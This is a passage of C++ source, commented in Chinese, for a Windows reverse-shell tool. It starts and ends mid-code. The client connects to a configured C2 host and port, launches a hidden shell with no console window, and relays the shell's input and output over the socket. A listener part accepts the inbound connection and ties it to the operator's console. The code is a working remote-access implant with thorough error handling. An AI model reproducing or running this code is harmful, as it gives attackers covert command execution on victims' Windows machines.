    HANDLE stdin_w = nullptr;                     // 子进程 stdin 管道的父进程写端（仅下行线程使用并关闭）
    HANDLE peer_closed_event = nullptr;           // 对端 FIN/RST 或上行发送失败时置位，通知主线程收尾
    HANDLE uplink_done_event = nullptr;           // stdout 与 stderr 两个上行线程都结束时置位
    std::atomic<int> stop{0};                     // 主线程收尾时置 1，通知工作线程停止
    std::atomic<int> uplink_active{2};            // 剩余上行线程数；减到 0 时半关闭套接字发送方向
    std::atomic<int> net_err{0};                  // 非主动停止时的 WSA 错误码，非 0 表示退出 2 E_NET
    std::atomic<long long> bytes_down{0};         // 套接字 -> 子进程 stdin 的字节数
    std::atomic<long long> bytes_up{0};           // 子进程 stdout/stderr -> 套接字的字节数
    SRWLOCK send_lock = SRWLOCK_INIT;             // 串行化两个上行线程对同一套接字的 send 块
    std::string remote_addr;                      // 对端 "IP:端口"，只读
};
RelayState g_relay;

// 每条上行线程的私有参数：管道读端由该线程独占并在退出时关闭。
struct UplinkArg {
    HANDLE pipe_read = nullptr;
    const char* name = "stdout";
};
UplinkArg g_uplink_args[2];

// 下行线程：recv(套接字) -> WriteFile(子进程 stdin 管道写端)。
// recv 返回 0 表示对端优雅关闭（FIN）：关闭 stdin 写端让子进程读到 EOF，并通知主线程。
DWORD WINAPI downlink_thread_proc(LPVOID) {
    RelayState& st = g_relay;
    char buf[kIoBufSize];
    for (;;) {
        if (st.stop.load()) break;
        const int n = recv(st.sock, buf, static_cast<int>(sizeof(buf)), 0);
        if (n > 0) {
            st.bytes_down.fetch_add(n);
            size_t off = 0;
            bool write_failed = false;
            while (off < static_cast<size_t>(n)) {
                if (st.stop.load()) { write_failed = true; break; }
                DWORD written = 0;
                if (!WriteFile(st.stdin_w, buf + off, static_cast<DWORD>(n - off), &written, nullptr)) {
                    const DWORD e = GetLastError();
                    if (st.stop.load()) { write_failed = true; break; }
                    // ERROR_BROKEN_PIPE / ERROR_NO_DATA：子进程已关闭 stdin 读端，下行方向结束，不影响上行输出。
                    if (e == ERROR_BROKEN_PIPE || e == ERROR_NO_DATA) {
                        log_event("INFO", "forward.stdin_closed", 0, "child closed stdin; downlink stopped", "", st.remote_addr);
                    } else {
                        log_event("WARN", "forward.error", 0, "WriteFile to child stdin failed: win32=" + std::to_string(e), "", st.remote_addr);
                    }
                    write_failed = true;
                    break;
                }
                if (written == 0) { write_failed = true; break; }
                off += written;
            }
            if (write_failed) break;
            continue;
        }
        if (n == 0) {
            if (!st.stop.load()) {
                log_event("INFO", "forward.peer_eof", 0, "peer closed sending side (recv=0); closing child stdin",
                          "", st.remote_addr, st.bytes_down.load());
                SetEvent(st.peer_closed_event);
            }
            break;
        }
        const int e = WSAGetLastError();
        // 主动收尾时 shutdown/closesocket 会让 recv 以 WSAEINTR/WSAENOTSOCK/WSAESHUTDOWN 等返回，不记为网络错误。
        if (st.stop.load() || e == WSAEINTR || e == WSAENOTSOCK || e == WSAESHUTDOWN) break;
        st.net_err.store(e);
        log_event("ERROR", "forward.error", 2, "recv from peer failed: " + wsa_desc(e), "E_NET", st.remote_addr, st.bytes_down.load());
        SetEvent(st.peer_closed_event);
        break;
    }
    // 关闭 stdin 写端：子进程读到 EOF 后自行退出（例如 cmd.exe 在输入结束后结束）。
    if (st.stdin_w) {
        CloseHandle(st.stdin_w);
        st.stdin_w = nullptr;
    }
    return 0;
}

// 上行线程：ReadFile(子进程 stdout 或 stderr 管道读端) -> send(套接字)。
// 两个线程共用 send_lock，保证每个 4 KiB 块完整发出后再换另一条流，避免块内字节交错。
DWORD WINAPI uplink_thread_proc(LPVOID param) {
    UplinkArg* arg = static_cast<UplinkArg*>(param);
    RelayState& st = g_relay;
    char buf[kIoBufSize];
    for (;;) {
        if (st.stop.load()) break;
        DWORD n = 0;
        if (!ReadFile(arg->pipe_read, buf, static_cast<DWORD>(sizeof(buf)), &n, nullptr)) {
            const DWORD e = GetLastError();
            if (st.stop.load()) break;
            // 匿名管道写端全部关闭后，读端返回 ERROR_BROKEN_PIPE，表示子进程该路输出结束。
            if (e == ERROR_BROKEN_PIPE || e == ERROR_HANDLE_EOF) {
                log_event("INFO", "forward.stream_eof", 0, std::string(arg->name) + " pipe reached EOF", "", st.remote_addr);
            } else {
                log_event("WARN", "forward.error", 0, std::string("ReadFile from ") + arg->name + " failed: win32=" + std::to_string(e),
                          "", st.remote_addr);
            }
            break;
        }
        if (n == 0) break;
        size_t off = 0;
        bool sent_ok = true;
        AcquireSRWLockExclusive(&st.send_lock);
        while (off < static_cast<size_t>(n)) {
            if (st.stop.load()) { sent_ok = false; break; }
            const int s = send(st.sock, buf + off, static_cast<int>(n - off), 0);
            if (s == SOCKET_ERROR) {
                const int e = WSAGetLastError();
                if (!st.stop.load()) {
                    st.net_err.store(e);
                    log_event("ERROR", "forward.error", 2, std::string("send to peer failed: ") + wsa_desc(e), "E_NET",
                              st.remote_addr, static_cast<long long>(n - off));
                    SetEvent(st.peer_closed_event);
                }
                sent_ok = false;
                break;
            }
            if (s == 0) { sent_ok = false; break; }
            off += static_cast<size_t>(s);
        }
        ReleaseSRWLockExclusive(&st.send_lock);
        if (off > 0) st.bytes_up.fetch_add(static_cast<long long>(off));
        if (!sent_ok) break;
    }
    // 本线程独占的管道读端在退出时关闭，避免句柄泄漏。
    if (arg->pipe_read) {
        CloseHandle(arg->pipe_read);
        arg->pipe_read = nullptr;
    }
    // 最后结束的上行线程负责发送 FIN（SD_SEND）并置位完成事件；主动收尾时不再发送。
    if (st.uplink_active.fetch_sub(1) == 1) {
        if (!st.stop.load()) shutdown(st.sock, SD_SEND);
        SetEvent(st.uplink_done_event);
    }
    return 0;
}

// 建立到 <C2_HOST>:<C2_PORT> 的 TCP 连接：socket 设非阻塞后 connect，select 等 writable/exceptfds，
// 用 getsockopt(SO_ERROR) 判断成功或具体错误；多个 getaddrinfo 结果共享总超时。
SOCKET connect_with_timeout(const Config& cfg, std::string& remote_addr, long long& elapsed_ms) {
    const std::string port_s = std::to_string(cfg.c2_port);
    const std::string target = cfg.c2_host + ":" + port_s;
    addrinfo hints{};
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_protocol = IPPROTO_TCP;
    addrinfo* res_raw = nullptr;
    const int gai = getaddrinfo(cfg.c2_host.c_str(), port_s.c_str(), &hints, &res_raw);
    if (gai != 0) {
        log_event("ERROR", "connect.fail", 2, std::string("getaddrinfo failed: ") + gai_strerrorA(gai), "E_NET", target);
        fatal(2, "E_NET", std::string("getaddrinfo failed for c2_host: ") + gai_strerrorA(gai));
    }
    AddrInfoGuard res;
    res.p = res_raw;

    const unsigned long long start = monotonic_ms();
    const unsigned long long deadline = start + static_cast<unsigned long long>(cfg.connect_timeout_ms);
    SOCKET connected_sock = INVALID_SOCKET;
    std::string connected_addr;
    int last_err = 0;
    bool last_timeout = false;
    bool cancelled = false;

    for (addrinfo* ai = res.p; ai && !cancelled; ai = ai->ai_next) {
        SOCKET s = socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
        if (s == INVALID_SOCKET) {
            last_err = WSAGetLastError();
            last_timeout = false;
            continue;
        }
        // FIONBIO != 0：非阻塞 connect，立即返回后由 select 等待完成（见官方 connect 文档）。
        u_long nonblocking = 1;
        if (ioctlsocket(s, FIONBIO, &nonblocking) == SOCKET_ERROR) {
            last_err = WSAGetLastError();
            last_timeout = false;
            closesocket(s);
            continue;
        }
        bool connected = false;
        const int cr = connect(s, ai->ai_addr, static_cast<int>(ai->ai_addrlen));
        if (cr == 0) {
            connected = true;  // 极少数情况下非阻塞 connect 也会立即成功
        } else {
            const int ce = WSAGetLastError();
            if (ce == WSAEWOULDBLOCK || ce == WSAEINPROGRESS || ce == WSAEALREADY) {
                for (;;) {
                    if (g_stop) { cancelled = true; break; }
                    const unsigned long long now = monotonic_ms();
                    if (now >= deadline) {
                        last_err = WSAETIMEDOUT;
                        last_timeout = true;
                        break;
                    }
                    const unsigned long long remain = deadline - now;
                    const unsigned long long slice = remain < kSelectSliceMs ? remain : kSelectSliceMs;
                    fd_set wf, ef;
                    FD_ZERO(&wf);
                    FD_ZERO(&ef);
                    FD_SET(s, &wf);
                    FD_SET(s, &ef);
                    timeval tv;
                    tv.tv_sec = static_cast<long>(slice / 1000);
                    tv.tv_usec = static_cast<long>((slice % 1000) * 1000);
                    // Windows 非阻塞 connect：成功报告在 writefds，失败报告在 exceptfds，两者都要查。
                    const int sr = select(0, nullptr, &wf, &ef, &tv);
                    if (sr == SOCKET_ERROR) {
                        last_err = WSAGetLastError();
                        last_timeout = false;
                        break;
                    }
                    if (sr == 0) continue;
                    int soerr = 0;
                    int optlen = static_cast<int>(sizeof(soerr));
                    if (FD_ISSET(s, &ef) || FD_ISSET(s, &wf)) {
                        if (getsockopt(s, SOL_SOCKET, SO_ERROR, reinterpret_cast<char*>(&soerr), &optlen) == SOCKET_ERROR) {
                            last_err = WSAGetLastError();
                            last_timeout = false;
                            break;
                        }
                        if (soerr != 0) {
                            last_err = soerr;
                            last_timeout = (soerr == WSAETIMEDOUT);
                            break;
                        }
                        if (FD_ISSET(s, &wf)) {
                            connected = true;  // SO_ERROR 为 0 且可写：连接建立成功
                            break;
                        }
                        // exceptfds 置位但 SO_ERROR 为 0 属异常组合，保守按连接被拒处理。
                        last_err = WSAECONNREFUSED;
                        last_timeout = false;
                        break;
                    }
                }
            } else {
                last_err = ce;
                last_timeout = (ce == WSAETIMEDOUT);
            }
        }
        if (connected) {
            connected_sock = s;
            connected_addr = sockaddr_to_string(ai->ai_addr, static_cast<int>(ai->ai_addrlen));
            break;
        }
        closesocket(s);
    }

    elapsed_ms = static_cast<long long>(monotonic_ms() - start);
    if (cancelled) return INVALID_SOCKET;
    if (connected_sock == INVALID_SOCKET) {
        const char* err = last_timeout ? "E_TIMEOUT" : "E_NET";
        log_event("ERROR", "connect.fail", 2, "TCP connect to " + target + " failed: " + wsa_desc(last_err),
                  err, target, -1, elapsed_ms);
        fatal(2, err, "connect to " + target + " failed: " + wsa_desc(last_err));
    }
    // 恢复阻塞模式：后续下行 recv 与上行 send 按阻塞语义工作，由 shutdown/closesocket 唤醒。
    u_long blocking = 0;
    if (ioctlsocket(connected_sock, FIONBIO, &blocking) == SOCKET_ERROR) {
        const int e = WSAGetLastError();
        closesocket(connected_sock);
        fatal(2, "E_NET", "ioctlsocket(FIONBIO=0) failed: " + wsa_desc(e));
    }
    remote_addr = connected_addr;
    return connected_sock;
}

int run_client(const Config& cfg) {
    const unsigned long long session_start = monotonic_ms();
    std::string remote_addr;
    long long connect_ms = 0;
    SocketGuard sock;
    sock.s = connect_with_timeout(cfg, remote_addr, connect_ms);
    if (sock.s == INVALID_SOCKET) {
        // 只在等待连接期间收到 Ctrl+C 时走到这里：未建立会话，按正常停止退出 0。
        log_event("INFO", "session.end", 0, "cancelled during connect (no session established)", "E_OK",
                  cfg.c2_host + ":" + std::to_string(cfg.c2_port), 0,
                  static_cast<long long>(monotonic_ms() - session_start));
        return 0;
    }
    log_event("INFO", "connect.ok", 0, "tcp connection established", "", remote_addr, -1, connect_ms);

    // 1) 三条匿名管道：SECURITY_ATTRIBUTES.bInheritHandle=TRUE 让子进程可继承；
    //    nSize=0 使用系统默认缓冲；父进程保留的 3 个端稍后用 SetHandleInformation 清除继承位。
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = static_cast<DWORD>(sizeof(sa));
    sa.lpSecurityDescriptor = nullptr;
    sa.bInheritHandle = TRUE;
    HandleGuard in_r, in_w, out_r, out_w, err_r, err_w;
    auto make_pipe = [&](HandleGuard& rd, HandleGuard& wr, const char* name) {
        HANDLE r = nullptr;
        HANDLE w = nullptr;
        if (!CreatePipe(&r, &w, &sa, 0)) {
            const DWORD e = GetLastError();
            if (e == ERROR_ACCESS_DENIED) fatal(4, "E_PERM", std::string("CreatePipe failed for ") + name + ": win32=" + std::to_string(e));
            fatal(2, "E_INTERNAL", std::string("CreatePipe failed for ") + name + ": win32=" + std::to_string(e));
        }
        rd.h = r;
        wr.h = w;
    };
    make_pipe(in_r, in_w, "stdin");
    make_pipe(out_r, out_w, "stdout");
    make_pipe(err_r, err_w, "stderr");
    log_event("INFO", "pipe.created", 0, "three anonymous pipes created for child stdio");

    // 2) 父进程自用的 3 个管道端禁止被子进程继承：stdin 写端、stdout 读端、stderr 读端。
    auto clear_inherit = [&](HANDLE h, const char* name) {
        if (!SetHandleInformation(h, HANDLE_FLAG_INHERIT, 0)) {
            const DWORD e = GetLastError();
            fatal(2, "E_INTERNAL", std::string("SetHandleInformation failed for ") + name + ": win32=" + std::to_string(e));
        }
    };
    clear_inherit(in_w.h, "stdin write end");
    clear_inherit(out_r.h, "stdout read end");
    clear_inherit(err_r.h, "stderr read end");

    // 3) --shell 转成可写宽字符命令行（CreateProcessW 会修改 lpCommandLine 缓冲区，不能用只读字面量）。
    bool utf8_ok = false;
    const std::wstring wcmd = utf8_to_wide_strict(cfg.shell_cmd, utf8_ok);
    if (!utf8_ok || wcmd.empty()) fatal(1, "E_ARG", "--shell is not valid UTF-8");
    std::vector<wchar_t> cmdline(wcmd.begin(), wcmd.end());
    cmdline.push_back(L'\0');

    // 4) 用 STARTUPINFOEX + PROC_THREAD_ATTRIBUTE_HANDLE_LIST 白名单继承 3 个子进程端，
    //    即便 bInheritHandles=TRUE 也只继承列表内句柄；列表只能包含可继承句柄。
    SIZE_T attr_size = 0;
    InitializeProcThreadAttributeList(nullptr, 1, 0, &attr_size);  // 首次调用按设计返回 FALSE 并给出所需字节数
    if (attr_size == 0) fatal(2, "E_INTERNAL", "InitializeProcThreadAttributeList size query failed");
    std::vector<unsigned char> attr_buf(attr_size);
    auto attr_list = reinterpret_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(attr_buf.data());
    if (!InitializeProcThreadAttributeList(attr_list, 1, 0, &attr_size)) {
        const DWORD e = GetLastError();
        fatal(2, "E_INTERNAL", "InitializeProcThreadAttributeList failed: win32=" + std::to_string(e));
    }
    HANDLE child_handles[3] = {in_r.h, out_w.h, err_w.h};
    if (!UpdateProcThreadAttribute(attr_list, 0, PROC_THREAD_ATTRIBUTE_HANDLE_LIST, child_handles, sizeof(child_handles),
                                   nullptr, nullptr)) {
        const DWORD e = GetLastError();
        DeleteProcThreadAttributeList(attr_list);
        fatal(2, "E_INTERNAL", "UpdateProcThreadAttribute(HANDLE_LIST) failed: win32=" + std::to_string(e));
    }

    STARTUPINFOEXW siex{};
    siex.StartupInfo.cb = static_cast<DWORD>(sizeof(siex));
    siex.StartupInfo.dwFlags = STARTF_USESTDHANDLES;  // 启用 hStdInput/hStdOutput/hStdError 重定向
    siex.StartupInfo.hStdInput = in_r.h;              // 子进程 stdin 读端
    siex.StartupInfo.hStdOutput = out_w.h;            // 子进程 stdout 写端
    siex.StartupInfo.hStdError = err_w.h;             // 子进程 stderr 写端
    siex.lpAttributeList = attr_list;

    // CREATE_NO_WINDOW：控制台子程序不创建可见控制台窗口；EXTENDED_STARTUPINFO_PRESENT：启用 STARTUPINFOEX。
    PROCESS_INFORMATION pi{};
    const BOOL cp_ok = CreateProcessW(nullptr, cmdline.data(), nullptr, nullptr, TRUE,
                                      CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT, nullptr, nullptr,
                                      &siex.StartupInfo, &pi);
    const DWORD cp_err = cp_ok ? 0 : GetLastError();
    DeleteProcThreadAttributeList(attr_list);  // 子进程创建后即可释放属性列表
    if (!cp_ok) {
        if (cp_err == ERROR_FILE_NOT_FOUND || cp_err == ERROR_PATH_NOT_FOUND) {
            fatal(1, "E_NOT_FOUND", "CreateProcessW shell not found: win32=" + std::to_string(cp_err));
        }
        if (cp_err == ERROR_ACCESS_DENIED) {
            fatal(4, "E_PERM", "CreateProcessW access denied: win32=" + std::to_string(cp_err));
        }
        fatal(2, "E_INTERNAL", "CreateProcessW failed: win32=" + std::to_string(cp_err));
    }
    HandleGuard h_process(pi.hProcess);
    {
        HandleGuard h_thread(pi.hThread);  // 主线程句柄本卡不需要，立即关闭避免泄漏
    }
    // 子进程已继承 3 个管道端，父进程关闭自己持有的子进程端，只保留 in_w/out_r/err_r。
    in_r.reset();
    out_w.reset();
    err_w.reset();
    log_event("INFO", "process.created", 0, "child process created: pid=" + std::to_string(pi.dwProcessId), "", remote_addr);

    // 5) 事件与共享状态：peer_closed 由工作线程置位，uplink_done 由最后结束的上行线程置位。
    HandleGuard peer_closed_event(CreateEventW(nullptr, TRUE, FALSE, nullptr));
    HandleGuard uplink_done_event(CreateEventW(nullptr, TRUE, FALSE, nullptr));
    if (!peer_closed_event || !uplink_done_event) {
        const DWORD e = GetLastError();
        TerminateProcess(h_process.h, 1);
        WaitForSingleObject(h_process.h, 2000);
        fatal(2, "E_INTERNAL", "CreateEventW failed: win32=" + std::to_string(e));
    }
    g_relay.sock = sock.s;
    g_relay.stdin_w = in_w.h;
    g_relay.peer_closed_event = peer_closed_event.h;
    g_relay.uplink_done_event = uplink_done_event.h;
    g_relay.stop.store(0);
    g_relay.uplink_active.store(2);
    g_relay.net_err.store(0);
    g_relay.bytes_down.store(0);
    g_relay.bytes_up.store(0);
    g_relay.remote_addr = remote_addr;
    g_uplink_args[0].pipe_read = out_r.h;
    g_uplink_args[0].name = "stdout";
    g_uplink_args[1].pipe_read = err_r.h;
    g_uplink_args[1].name = "stderr";

    // 6) 三个工作线程：1 个下行（recv -> 子进程 stdin），2 个上行（stdout/stderr -> send）。
    //    线程创建成功后才把对应管道句柄的所有权转交给线程（release 防止守卫重复关闭）。
    HandleGuard down_thread, out_thread, err_thread;
    auto fail_threads = [&](const char* what, DWORD e) -> void {
        g_relay.stop.store(1);
        shutdown(sock.s, SD_BOTH);
        TerminateProcess(h_process.h, 1);
        WaitForSingleObject(h_process.h, 2000);
        if (down_thread) WaitForSingleObject(down_thread.h, kThreadStopWaitMs);
        if (out_thread) WaitForSingleObject(out_thread.h, kThreadStopWaitMs);
        if (err_thread) WaitForSingleObject(err_thread.h, kThreadStopWaitMs);
        if (out_thread) out_r.release();   // 线程已关闭或随进程退出，守卫不再重复关闭
        if (err_thread) err_r.release();
        if (down_thread) in_w.release();
        fatal_thread(what, e);
    };
    {
        HANDLE t = CreateThread(nullptr, 0, downlink_thread_proc, nullptr, 0, nullptr);
        if (!t) fail_threads("downlink", GetLastError());
        down_thread.h = t;
        in_w.release();  // stdin 写端交给下行线程，由其退出时关闭
    }
    {
        HANDLE t = CreateThread(nullptr, 0, uplink_thread_proc, &g_uplink_args[0], 0, nullptr);
        if (!t) fail_threads("stdout uplink", GetLastError());
        out_thread.h = t;
        out_r.release();
    }
    {
        HANDLE t = CreateThread(nullptr, 0, uplink_thread_proc, &g_uplink_args[1], 0, nullptr);
        if (!t) fail_threads("stderr uplink", GetLastError());
        err_thread.h = t;
        err_r.release();
    }
    log_event("INFO", "forward.start", 0, "bidirectional relay started (1 downlink + 2 uplink threads)", "", remote_addr);

    // 7) 主线程等待子进程结束、对端关闭或 Ctrl+C。
    std::string reason = "child exited";
    for (;;) {
        if (g_stop) { reason = "console stop"; break; }
        const DWORD w = WaitForSingleObject(h_process.h, kSelectSliceMs);
        if (w == WAIT_OBJECT_0) { reason = "child exited"; break; }
        if (WaitForSingleObject(peer_closed_event.h, 0) == WAIT_OBJECT_0) {
            // 对端关闭或网络错误：子进程 stdin 已由下行线程关闭，给它 kPeerCloseGraceMs 自行退出；
            // 超时仍未退出则 TerminateProcess，避免留下孤儿 shell。
            if (WaitForSingleObject(h_process.h, kPeerCloseGraceMs) == WAIT_OBJECT_0) {
                reason = "child exited after peer close";
            } else {
                TerminateProcess(h_process.h, 1);
                WaitForSingleObject(h_process.h, 2000);
                reason = "peer closed, child terminated";
            }
            break;
        }
    }

    const bool console_stop = (g_stop != 0);
    const int net_err = g_relay.net_err.load();
    if (console_stop) reason = "console stop";

    // 8) 收尾：通知线程停止，若子进程仍存活则强制结束，让上行线程把剩余输出发完。
    g_relay.stop.store(1);
    if (WaitForSingleObject(h_process.h, 0) == WAIT_TIMEOUT) {
        TerminateProcess(h_process.h, 1);
        WaitForSingleObject(h_process.h, 2000);
    }
    if (WaitForSingleObject(uplink_done_event.h, kThreadStopWaitMs) != WAIT_OBJECT_0) {
        log_event("WARN", "forward.uplink_timeout", 0, "uplink threads did not finish within 3000 ms", "", remote_addr);
    }
    // 关闭套接字唤醒仍阻塞在 recv 的下行线程；工作线程以 stop 标志区分主动关闭与连接错误。
    shutdown(sock.s, SD_BOTH);
    sock.reset();
    if (down_thread) {
        if (WaitForSingleObject(down_thread.h, kThreadStopWaitMs) != WAIT_OBJECT_0) {
            log_event("WARN", "forward.downlink_timeout", 0, "downlink thread did not finish within 3000 ms", "", remote_addr);
        }
    }
    if (out_thread && WaitForSingleObject(out_thread.h, 1000) != WAIT_OBJECT_0) {
        log_event("WARN", "forward.uplink_timeout", 0, "stdout uplink thread still running during cleanup", "", remote_addr);
    }
    if (err_thread && WaitForSingleObject(err_thread.h, 1000) != WAIT_OBJECT_0) {
        log_event("WARN", "forward.uplink_timeout", 0, "stderr uplink thread still running during cleanup", "", remote_addr);
    }

    DWORD child_code = 0;
    GetExitCodeProcess(h_process.h, &child_code);
    log_event("INFO", "process.exited", 0, "child process exited: code=" + std::to_string(child_code), "", remote_addr);

    // 退出码分类：连接被重置/发送失败等非主动停止的网络错误退出 2（E_NET）；其余正常收尾退出 0。
    int final_rc = 0;
    std::string final_err = "E_OK";
    if (net_err != 0 && !console_stop) {
        final_rc = 2;
        final_err = "E_NET";
    }
    const long long down = g_relay.bytes_down.load();
    const long long up = g_relay.bytes_up.load();
    log_event(final_rc == 0 ? "INFO" : "ERROR", "session.end", final_rc,
              "session ended: reason=" + reason + " downlink_bytes=" + std::to_string(down) +
                  " uplink_bytes=" + std::to_string(up) + " child_code=" + std::to_string(child_code) +
                  (net_err != 0 ? " last_wsa=" + wsa_desc(net_err) : std::string()),
              final_err, remote_addr, down + up, static_cast<long long>(monotonic_ms() - session_start));
    return final_rc;
}

// ---------------------------------------------------------------------------
// 八、监听端（listen）：bind -> listen -> accept 一次连接，再在套接字与本进程 stdin/stdout 间中继
// 监听套接字在 accept 成功后立即关闭，端口随即释放；本进程只处理一个对端，对端关闭后退出 0。
// ---------------------------------------------------------------------------
struct ListenerStdinCtx {
    SOCKET sock = INVALID_SOCKET;        // 已接受的连接套接字
    HANDLE stdin_h = nullptr;            // 本进程标准输入句柄
    std::atomic<int> stop{0};            // 主线程收尾时置 1
    std::atomic<int> send_err{0};        // 输入方向 send 失败的 WSA 错误码
    std::atomic<long long> bytes_up{0};  // stdin -> 套接字的字节数
    std::string remote_addr;             // 对端 "IP:端口"
};
ListenerStdinCtx g_listen_in;

// 监听端的输入线程：ReadFile(本进程 stdin) -> send(套接字)。
// stdin 读到 EOF 时只调用 shutdown(SD_SEND) 半关闭发送方向，主线程仍继续接收对端剩余输出。
DWORD WINAPI listener_stdin_thread_proc(LPVOID) {
    ListenerStdinCtx& c = g_listen_in;
    char buf[kIoBufSize];
    for (;;) {
        if (c.stop.load()) break;
        DWORD n = 0;
        if (!ReadFile(c.stdin_h, buf, static_cast<DWORD>(sizeof(buf)), &n, nullptr)) {
            const DWORD e = GetLastError();
            if (c.stop.load() || e == ERROR_OPERATION_ABORTED) break;  // CancelSynchronousIo 取消挂起的读操作
            if (e == ERROR_BROKEN_PIPE || e == ERROR_HANDLE_EOF) {
                log_event("INFO", "stdin.eof", 0, "stdin reached EOF; half-closed send direction (SD_SEND)", "", c.remote_addr);
                shutdown(c.sock, SD_SEND);
                break;
            }
            log_event("WARN", "stdin.read_failed", 0, "ReadFile from stdin failed: win32=" + std::to_string(e), "", c.remote_addr);
            break;
        }
        if (n == 0) {
            log_event("INFO", "stdin.eof", 0, "stdin reached EOF; half-closed send direction (SD_SEND)", "", c.remote_addr);
            shutdown(c.sock, SD_SEND);
            break;
        }
        size_t off = 0;
        bool send_ok = true;
        while (off < static_cast<size_t>(n)) {
            if (c.stop.load()) { send_ok = false; break; }
            const int s = send(c.sock, buf + off, static_cast<int>(n - off), 0);
            if (s == SOCKET_ERROR) {
                const int e = WSAGetLastError();
                if (!c.stop.load()) {
                    c.send_err.store(e);
                    log_event("ERROR", "forward.error", 2, "send to peer failed: " + wsa_desc(e), "E_NET", c.remote_addr,
                              static_cast<long long>(n - off));
                    shutdown(c.sock, SD_BOTH);  // 唤醒主线程的 recv
                }
                send_ok = false;
                break;
            }
            if (s == 0) { send_ok = false; break; }
            off += static_cast<size_t>(s);
            c.bytes_up.fetch_add(s);
        }
        if (!send_ok) break;
    }
    return 0;
}

// 监听端错误分类：端口已占用归 2 E_NET；权限拒绝/保留端口归 4 E_PERM；地址不属于本机归 1 E_ARG。
void fatal_bind(int e, const std::string& where) {
    if (e == WSAEADDRINUSE) fatal(2, "E_NET", where + " failed: " + wsa_desc(e) + " (port already in use)");
    if (e == WSAEACCES) fatal(4, "E_PERM", where + " failed: " + wsa_desc(e) + " (port or address denied)");
    if (e == WSAEADDRNOTAVAIL) fatal(1, "E_ARG", where + " failed: " + wsa_desc(e) + " (listen_host is not a local address)");
    fatal(2, "E_NET", where + " failed: " + wsa_desc(e));
}

int run_listen(const Config& cfg) {
    const unsigned long long listen_start = monotonic_ms();
    const std::string port_s = std::to_string(cfg.c2_port);
    const std::string local_target = cfg.listen_host + ":" + port_s;
    addrinfo hints{};
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_protocol = IPPROTO_TCP;
    addrinfo* res_raw = nullptr;
    const int gai = getaddrinfo(cfg.listen_host.c_str(), port_s.c_str(), &hints, &res_raw);
    if (gai != 0) {
        log_event("ERROR", "listen.fail", 2, std::string("getaddrinfo failed for listen_host: ") + gai_strerrorA(gai), "E_NET");
        fatal(2, "E_NET", std::string("getaddrinfo failed for listen_host: ") + gai_strerrorA(gai));
    }
    AddrInfoGuard res;
    res.p = res_raw;

    // 1) socket + bind：不设置 SO_REUSEADDR，确保已被占用的端口稳定返回 WSAEADDRINUSE（便于验证端口占用分支）。
    SOCKET ls = INVALID_SOCKET;
    int last_err = 0;
    for (addrinfo* ai = res.p; ai; ai = ai->ai_next) {
        ls = socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
        if (ls == INVALID_SOCKET) {
            last_err = WSAGetLastError();
            continue;
        }
        if (bind(ls, ai->ai_addr, static_cast<int>(ai->ai_addrlen)) == 0) break;
        last_err = WSAGetLastError();
        closesocket(ls);
        ls = INVALID_SOCKET;
    }
    if (ls == INVALID_SOCKET) {
        log_event("ERROR", "bind.fail", 2, "bind failed on " + local_target + ": " + wsa_desc(last_err),
                  last_err == WSAEACCES ? "E_PERM" : (last_err == WSAEADDRNOTAVAIL ? "E_ARG" : "E_NET"));
        fatal_bind(last_err, "bind");
    }
    SocketGuard listen_sock;
    listen_sock.s = ls;

    // 2) listen：SOMAXCONN 由提供程序取合理的最大待连队列（官方 listen 文档）。
    if (listen(ls, SOMAXCONN) == SOCKET_ERROR) {
        const int e = WSAGetLastError();
        log_event("ERROR", "listen.fail", 2, "listen failed on " + local_target + ": " + wsa_desc(e), "E_NET");
        fatal(2, "E_NET", "listen failed: " + wsa_desc(e));
    }
    log_event("INFO", "listen.ready", 0, "listening on " + local_target + "; waiting for one inbound TCP connection");

    // 3) accept：先用 select 等监听套接字可读（200ms 分片检查 Ctrl+C），再调用 accept 取第一个连接。
    SOCKET cs = INVALID_SOCKET;
    std::string remote_addr;
    while (cs == INVALID_SOCKET) {
        if (g_stop) {
            listen_sock.reset();
            log_event("INFO", "session.end", 0, "listener stopped before accept (console stop)", "E_OK", "", 0,
                      static_cast<long long>(monotonic_ms() - listen_start));
            return 0;
        }
        fd_set rf;
        FD_ZERO(&rf);
        FD_SET(ls, &rf);
        timeval tv;
        tv.tv_sec = 0;
        tv.tv_usec = static_cast<long>(kSelectSliceMs * 1000);
        const int sr = select(0, &rf, nullptr, nullptr, &tv);
        if (sr == SOCKET_ERROR) {
            const int e = WSAGetLastError();
            if (e == WSAEINTR) continue;
            log_event("ERROR", "accept.fail", 2, "select on listening socket failed: " + wsa_desc(e), "E_NET");
            fatal(2, "E_NET", "select on listening socket failed: " + wsa_desc(e));
        }
        if (sr == 0) continue;
        sockaddr_storage peer{};
        int peer_len = static_cast<int>(sizeof(peer));
        cs = accept(ls, reinterpret_cast<sockaddr*>(&peer), &peer_len);
        if (cs == INVALID_SOCKET) {
            const int e = WSAGetLastError();
            // 对端在 accept 前中止（WSAECONNRESET）或短暂无连接（WSAEWOULDBLOCK）时继续等待下一个连接。
            if (e == WSAEWOULDBLOCK || e == WSAECONNRESET || e == WSAEINTR) {
                log_event("WARN", "accept.retry", 0, "accept interrupted, retrying: " + wsa_desc(e));
                continue;
            }
            log_event("ERROR", "accept.fail", 2, "accept failed: " + wsa_desc(e), "E_NET");
            fatal(2, "E_NET", "accept failed: " + wsa_desc(e));
        }
        remote_addr = sockaddr_to_string(reinterpret_cast<sockaddr*>(&peer), peer_len);
    }
    const long long accept_ms = static_cast<long long>(monotonic_ms() - listen_start);
    log_event("INFO", "accept.ok", 0, "inbound connection accepted", "", remote_addr, -1, accept_ms);
    // accept 成功即不再需要监听套接字：关闭它释放监听端口，只保留已连接的 cs。
    listen_sock.reset();

    // 4) 中继：启动 stdin -> 套接字线程；主线程执行 套接字 -> stdout。
    SocketGuard peer_sock;
    peer_sock.s = cs;
    g_listen_in.sock = cs;
    g_listen_in.stdin_h = GetStdHandle(STD_INPUT_HANDLE);
    g_listen_in.stop.store(0);
    g_listen_in.send_err.store(0);
    g_listen_in.bytes_up.store(0);
    g_listen_in.remote_addr = remote_addr;

    HandleGuard stdin_thread;
